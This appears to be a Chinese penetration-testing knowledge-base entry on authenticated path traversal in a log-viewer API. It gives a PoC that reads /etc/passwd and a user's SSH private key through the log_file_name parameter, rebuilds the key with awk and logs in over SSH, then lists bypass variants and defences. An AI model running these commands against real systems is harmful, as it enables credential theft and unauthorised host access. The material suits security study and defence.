---
id: web-generic-file-inclusion-log-reader-log-file-name-traversal-ssh-key
title: 日志查看接口 log_file_name 路径遍历：已认证任意文件读取到 SSH 私钥登录主机
type: scenario
domain: web
path: web/generic/file-inclusion
technique: authenticated-log-reader-path-traversal-ssh-key
tags:
- arbitrary-file-read
- path-traversal
- log
- ssh-key
- linux
- jwt
- authenticated
- post-exploitation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1098
  verified_at: '2026-12-13T00:27:04+08:00'
  notes: 已对照原文全文及31张图核对；log_file_name多级穿越读etc/passwd与id_rsa、awk还原私钥、ssh登录均与图18-23一致
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-log-reader-log-file-name-traversal-ssh-key/
draft: false
kb_aliases:
- 日志读取功能目录遍历
- log_file_name ../../etc/passwd
- read/log 接口任意文件读取
- JSON 转义私钥还原
- 管理员日志接口读 id_rsa
---

## 一句话结论

日志查看类接口若把用户传入的文件名直接拼进“日志目录 + 文件名”打开，且没有做路径规范化与根目录白名单，持有管理员 JWT 的攻击者可用 `../../` 穿越到任意路径，先读 `/etc/passwd` 枚举用户，再读该用户的 `~/.ssh/id_rsa`，用私钥 `ssh -i` 登录主机，把 Web 层权限升级为系统 shell。

## 原理

- 日志查看功能的典型实现是 `open(os.path.join(LOG_DIR, log_file_name))` 后把内容返回给前端。只要 `log_file_name` 里带 `../`，`os.path.join` 拼接出的路径就会跳出日志目录；若后端没有 `realpath`/`abspath` 后做 `startsWith(LOG_DIR)` 校验，穿越即成立。
- 该接口通常只校验“是否登录/是否管理员”，把文件路径当作已受信任的输入，鉴权通过后不再做路径约束；权限边界完全取决于 Web 进程的操作系统读权限。
- Linux 下 `/etc/passwd` 全局可读，可用来枚举真实用户与家目录；家目录常见 `755`，若 Web 服务以该用户（或 root）运行，`~/.ssh/id_rsa` 虽为 `600` 也在读取者权限范围内。
- 私钥是静态认证材料：取回本地 `chmod 600` 后即可用 `ssh -i` 完成公钥认证，不需要目标侧再触发任何漏洞。
- 日志接口常把内容包成 JSON 对象返回（文件名作为键、文件行作为数组元素），每行带引号和 `\n` 转义；用 `awk -F'"' '{print $2}'` 取引号内内容、再按 `\` 切掉行尾转义，即可还原成可用的私钥文本。

## 触发条件

- 目标暴露日志查看/读取 API（常见于 Swagger 文档中的 `read/log`、`view/logs`、`getLog` 等端点），参数为文件名。
- 攻击者持有可访问该接口的凭证（本文为 APK 泄露的管理员 JWT；也常见于接口本身鉴权缺失）。
- 后端未做路径规范化与日志目录白名单，且 Web 进程对目标文件有读权限。
- 目标开放 SSH，且对应用户配置了可用的私钥认证。

## 利用步骤

1. 从接口文档（Swagger/OpenAPI）确认日志读取端点与参数名，例如 `GET /api/v1/admin/read/log?log_file_name=...`。
2. 用管理员 token 认证后，把参数改为多级相对路径读取 `/etc/passwd`：`log_file_name=../../../../../../etc/passwd`（URL 编码 `..%2F`），确认返回文件内容。
3. 从 `/etc/passwd` 中筛选带家目录的普通用户（如 `<user>:x:1000:1000:...:/home/<user>:/bin/bash`）。
4. 读取该用户的私钥：`log_file_name=../../../../../../home/<user>/.ssh/id_rsa`；响应通常为 JSON 包裹的逐行数组，保存后按 `awk` 两段过滤还原。
5. 将私钥写入文件并 `chmod 600`，`ssh <user>@<target> -i id_rsa` 登录，建立立足点。

## PoC

```http
GET /api/v1/admin/read/log?log_file_name=..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
Host: <api-host>
Authorization: <Admin JWT>
Accept: application/json
```

```bash
# 读 SSH 私钥
curl -s "http://<api-host>/api/v1/admin/read/log?log_file_name=..%2F..%2F..%2F..%2F..%2F..%2Fhome%2F<user>%2F.ssh%2Fid_rsa" \
  -H "Authorization: <Admin JWT>" -o sou

# 还原 JSON 数组中的私钥：先去双引号，再按反斜杠切掉 \n 转义
cat sou | awk -F'"' '{print $2}' | awk -F '\' '{print $1}' > id_rsa
chmod 600 id_rsa
ssh <user>@<target> -i id_rsa
```

## 变体与关联

- 变体：接口只监听 `127.0.0.1` 时，可先通过 SSH 本地转发 `ssh -L 8888:127.0.0.1:8888 <user>@<target>` 把内部 Swagger/日志接口拉到本地再打（本文内部端口即暴露同一套 API）。
- 变体：参数除 `../` 外还可尝试绝对路径、`....//`、URL 双重编码、Windows 下 `..\`；不同框架对路径的规范化时机不同。
- 关联：[[mobile-android-apk-hardcoded-admin-jwt-api-takeover]]（管理员 token 的来源）；[[web-generic-file-inclusion-bash-history-ssh-key-host-takeover]]（拿到任意文件读取后读 `.bash_history`/私钥的通用后利用链）；[[pentest-privilege-escalation-credential-file-harvesting]]（本地视角的凭据搜索）。
- 边界：后端做了根目录白名单或 `realpath` 前缀校验时不成立；进程以专用低权用户运行且目标私钥属主隔离时读不到。

## 检测与防御

- 修复：日志文件名改为白名单映射或 ID 索引，不接受用户直接传路径；必须拼接时用 `realpath` 后校验 `startsWith(日志根目录)`，拒绝绝对路径与 `..`。
- 加固：日志目录与家目录权限隔离，Web 服务以专用低权用户运行，私钥 `600`；管理接口与日志接口的 token 短时效、可吊销。
- 检测：WAF/访问日志中 `log_file_name` 等参数出现 `../`、`%2F`、`/etc/passwd`、`.ssh` 的请求；同一 token 短时间读取系统文件；随后来自新 IP 的 SSH 登录。
